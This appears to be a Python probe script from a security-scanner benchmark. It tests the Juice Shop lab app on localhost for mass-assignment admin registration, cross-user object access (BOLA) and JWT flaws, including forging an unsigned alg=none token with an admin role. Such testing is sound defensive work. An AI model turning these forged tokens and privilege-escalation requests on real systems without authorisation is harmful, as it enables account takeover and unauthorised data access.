#!/usr/bin/env python3
"""Workflow probes for the Juice Shop benchmark (phase 3).

Runs against the local lab target only (the benchmark script binds it to
127.0.0.1): mass-assignment registration, two-user BOLA, and JWT checks.
Credentials and tokens live only in this process's memory/environment and
are never printed, logged, or written to the probes report — evidence
records status codes, field names, roles and record counts only.

Usage: SPYDER_AUTH_TOKEN=<user A token> workflow_probes.py <target> <out.json> [report-dir]
The user-A token comes from the environment so it never appears in argv.
"""
from __future__ import annotations
import base64, glob, json, os, re, secrets, sys, time
import urllib.error, urllib.request
from urllib.parse import urljoin, urlparse

STRONG_KEY_NAMES = {"password", "passwordhash", "deluxetoken", "totpsecret",
                    "token", "accesstoken", "secret", "apikey"}
USER_LIKE_KEYS = {"email", "role", "userid", "user", "owner", "basket",
                  "order", "products", "username"}


def _norm(key) -> str:
    text = re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", str(key))
    return re.sub(r"[^a-z0-9]", "", text.lower())


def call(target, method, path, payload=None, token=None):
    url = path if path.startswith(("http://", "https://")) else urljoin(target + "/", path.lstrip("/"))
    data = json.dumps(payload).encode() if payload is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            raw = resp.read() or b"{}"
            try:
                return resp.status, json.loads(raw)
            except Exception:
                return resp.status, {}
    except urllib.error.HTTPError as exc:
        try:
            return exc.code, json.loads(exc.read() or b"{}")
        except Exception:
            return exc.code, {}
    except Exception:
        return 0, {}


def find_values(data, wanted):
    """All values whose normalised key is in `wanted`, recursively."""
    out = []
    if isinstance(data, dict):
        for key, value in data.items():
            if _norm(key) in wanted:
                out.append(value)
            out.extend(find_values(value, wanted))
    elif isinstance(data, list):
        for item in data:
            out.extend(find_values(item, wanted))
    return out


def role_of(data, email=None):
    """Role string from a response; with email, only that record's role."""
    if email and isinstance(data, dict):
        records = data.get("data") if isinstance(data.get("data"), list) else None
        if records:
            for record in records:
                if isinstance(record, dict) and record.get("email") == email:
                    return record.get("role")
            return None
    roles = [r for r in find_values(data, {"role"}) if isinstance(r, str)]
    return roles[0] if roles else None


def register(target, extra=None):
    """Register a random lab user; returns (email, status, body). Password
    is generated here, used for login inside this process, never returned."""
    email = f"spyder-{secrets.token_hex(6)}@example.local"
    password = "Sp-" + secrets.token_urlsafe(18)
    payload = {"email": email, "password": password, "passwordRepeat": password}
    if extra:
        payload.update(extra)
    status, body = call(target, "POST", "/api/Users", payload)
    if status not in (200, 201):
        q_status, questions = call(target, "GET", "/api/SecurityQuestions")
        items = questions.get("data") if isinstance(questions, dict) else None
        if q_status == 200 and items:
            payload["securityQuestion"] = items[0]
            payload["securityAnswer"] = secrets.token_hex(8)
            status, body = call(target, "POST", "/api/Users", payload)
    token = None
    if status in (200, 201):
        l_status, l_body = call(target, "POST", "/rest/user/login",
                                {"email": email, "password": password})
        if l_status == 200 and isinstance(l_body, dict):
            token = (l_body.get("authentication") or {}).get("token")
    return email, status, body, token


def finding(type_, severity, confidence, url, method, evidence, auth_state="authenticated"):
    return {"type": type_, "severity": severity, "confidence": confidence,
            "url": url, "method": method, "evidence": evidence,
            "auth_state": auth_state, "scanner": "workflow-probes"}


def probe_mass_assignment(target):
    email, status, body, token = register(target, extra={"role": "admin"})
    if status not in (200, 201):
        return [], f"mass-assignment registration failed (HTTP {status})"
    role = role_of(body, email)
    if role is None and token:
        _, who = call(target, "GET", "/rest/user/whoami", token=token)
        role = role_of(who, email)
    if role is None and token:
        _, details = call(target, "GET", "/rest/user/authentication-details/", token=token)
        role = role_of(details, email)
    if role == "admin":
        return [finding(
            "Mass Assignment", "critical", "confirmed",
            urljoin(target + "/", "api/Users"), "POST",
            "Registering with an extra role=admin field created an account "
            "whose role is admin (verified via registration/whoami role "
            "field; credentials not recorded).")], "mass assignment: admin role granted"
    return [], f"mass assignment: role stayed {role or 'unknown'} (no finding)"


def _user_like(data) -> bool:
    if not isinstance(data, (dict, list)) or not data:
        return False
    keys = set()

    def walk(node):
        if isinstance(node, dict):
            for k, v in node.items():
                keys.add(_norm(k))
                walk(v)
        elif isinstance(node, list):
            for item in node:
                walk(item)

    walk(data)
    return bool(keys & (USER_LIKE_KEYS | STRONG_KEY_NAMES))


def probe_bola(target, token_a, report_dir=None):
    """User B reads object IDs that are not B's; private user-like data
    returned is BOLA. User A is the benchmark scan identity (token only)."""
    email_b, status_b, _body_b, token_b = register(target)
    if not token_b:
        return [], f"BOLA skipped: second lab user registration/login failed (HTTP {status_b})"
    templates = {"/rest/basket/{id}", "/api/Users/{id}"}
    if report_dir:
        for path in glob.glob(os.path.join(report_dir, "**", "report_*.json"), recursive=True):
            try:
                with open(path, encoding="utf-8") as fh:
                    data = json.load(fh)
            except Exception:
                continue
            for f in data.get("findings", []):
                template = f.get("endpoint_template") or ""
                if "{id}" in template and any(
                        m in template.lower() for m in ("basket", "user", "order", "account")):
                    templates.add(template)
    # B's own IDs, so reading B's own object is never flagged.
    own_ids = set()
    _, who = call(target, "GET", "/rest/user/whoami", token=token_b)
    for value in find_values(who, {"id", "bid", "basketid", "userid"}):
        if isinstance(value, (int, str)) and str(value).isdigit():
            own_ids.add(str(value))
    findings, checked = [], 0
    for template in sorted(templates):
        for object_id in ("1", "2", "3"):
            if object_id in own_ids:
                continue
            path = template.replace("{id}", object_id)
            if urlparse(path).netloc and urlparse(path).netloc != urlparse(target).netloc:
                continue  # scope: target host only
            status, body = call(target, "GET", path, token=token_b)
            checked += 1
            if status == 200 and _user_like(body):
                findings.append(finding(
                    "Broken Object Level Authorization", "high", "strong",
                    urljoin(target + "/", path.lstrip("/")), "GET",
                    f"Second lab user read {template} id={object_id} (not their "
                    f"own object) and received user-like data (HTTP 200); "
                    "field values not recorded."))
                break  # one proof per template is enough
    return findings, f"BOLA: {checked} object probes, {len(findings)} finding(s)"


def _b64url_decode(segment):
    segment += "=" * (-len(segment) % 4)
    return json.loads(base64.urlsafe_b64decode(segment.encode()))


def _b64url_encode(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def probe_jwt(target, token):
    findings = []
    if not token or token.count(".") != 2:
        return findings, "JWT: no lab token available"
    try:
        header = _b64url_decode(token.split(".")[0])
        payload = _b64url_decode(token.split(".")[1])
    except Exception:
        return findings, "JWT: token not decodable as JWT"
    claims = sorted(payload.keys())
    exp, iat = payload.get("exp"), payload.get("iat")
    if not exp:
        findings.append(finding(
            "JWT Weakness", "low", "potential", urljoin(target + "/", "rest/user/whoami"),
            "GET", f"Lab token has no exp claim (claims present: {', '.join(claims)}); "
                   "tokens that never expire cannot be aged out."))
    elif iat and isinstance(exp, (int, float)) and exp - iat > 30 * 24 * 3600:
        findings.append(finding(
            "JWT Weakness", "low", "potential", urljoin(target + "/", "rest/user/whoami"),
            "GET", f"Lab token lifetime exceeds 30 days (claims present: "
                   f"{', '.join(claims)}); long-lived tokens widen theft impact."))
    # alg=none acceptance: tampered token must actually be accepted.
    forged_payload = dict(payload)
    data = forged_payload.get("data")
    if isinstance(data, dict):
        data = dict(data); data["role"] = "admin"; forged_payload["data"] = data
    forged_payload["role"] = "admin"
    forged = f"{_b64url_encode({'alg': 'none', 'typ': 'JWT'})}.{_b64url_encode(forged_payload)}."
    status, body = call(target, "GET", "/rest/user/whoami", token=forged)
    user = body.get("user") if isinstance(body, dict) else None
    accepted = status == 200 and bool(user) and _user_like(body)
    if accepted:
        findings.append(finding(
            "JWT Weakness", "critical", "confirmed",
            urljoin(target + "/", "rest/user/whoami"), "GET",
            "Unsigned alg=none token with role=admin was accepted by whoami "
            "(HTTP 200 with a user object); signature verification is missing."))
    return findings, (f"JWT: alg={header.get('alg')}, claims={','.join(claims)}, "
                      f"none-token {'ACCEPTED' if accepted else 'rejected'}")


def run_probes(target, token_a, report_dir=None):
    findings, notes = [], []
    for probe in (lambda: probe_mass_assignment(target),
                  lambda: probe_bola(target, token_a, report_dir),
                  lambda: probe_jwt(target, token_a)):
        try:
            found, note = probe()
        except Exception as exc:  # one probe failing must not kill the rest
            found, note = [], f"probe error: {type(exc).__name__}"
        findings.extend(found)
        notes.append(note)
    return {"target": target, "generated_at": int(time.time()),
            "findings": findings, "notes": notes}


def main(argv):
    if len(argv) < 3:
        print("usage: workflow_probes.py <target> <out.json> [report-dir]", file=sys.stderr)
        return 2
    target, out_path = argv[1], argv[2]
    report_dir = argv[3] if len(argv) > 3 else None
    token_a = os.environ.get("SPYDER_AUTH_TOKEN", "")
    result = run_probes(target, token_a, report_dir)
    with open(out_path, "w", encoding="utf-8") as fh:
        json.dump(result, fh, indent=2)
    print(f"Workflow probes: {len(result['findings'])} finding(s) -> {out_path}")
    for note in result["notes"]:
        print(f"  {note}")
    for f in result["findings"]:
        print(f"  [{f['severity']:8}] {f['type']} ({f['method']} {urlparse(f['url']).path})")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
